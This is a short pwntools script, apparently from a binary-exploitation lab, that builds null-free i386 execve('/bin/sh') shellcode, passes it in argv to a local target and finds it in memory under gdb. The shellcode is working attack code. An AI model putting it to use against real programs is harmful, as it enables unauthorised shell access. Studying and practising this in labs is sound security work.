#!/usr/bin/env python3
from pwn import *

# Configuration
context.arch = 'i386'
context.log_level = 'info'

# Null-free shellcode from lab3
shellcode = asm('''
    /* execve(path='/bin///sh', argv=['sh'], envp=0) */
    /* push '/bin///sh\x00' */
    push 0x68
    push 0x732f2f2f
    push 0x6e69622f
    mov ebx, esp
    /* push argument array ['sh\x00'] */
    /* push 'sh\x00\x00' */
    push 0x1010101
    xor dword ptr [esp], 0x1016972
    xor ecx, ecx
    push ecx /* null terminate */
    push 4
    pop ecx
    add ecx, esp
    push ecx /* 'sh\x00' */
    mov ecx, esp
    xor edx, edx
    /* call execve() */
    push 0x4b /* 0xb */
    pop eax
    xor eax, 0x40
    int 0x80
''')

print(f"[*] Shellcode: {shellcode.hex()}")
print(f"[*] Looking for 'jhh' bytes: {bytes([0x6a, 0x68]).hex()}")

# Create process with shellcode in argv[1] and debug with gdb
argv_with_shellcode = ['./target', shellcode]

p = gdb.debug(argv_with_shellcode, env={}, gdbscript='''
init-pwndbg
break main
continue
search jhh
''')

p.interactive()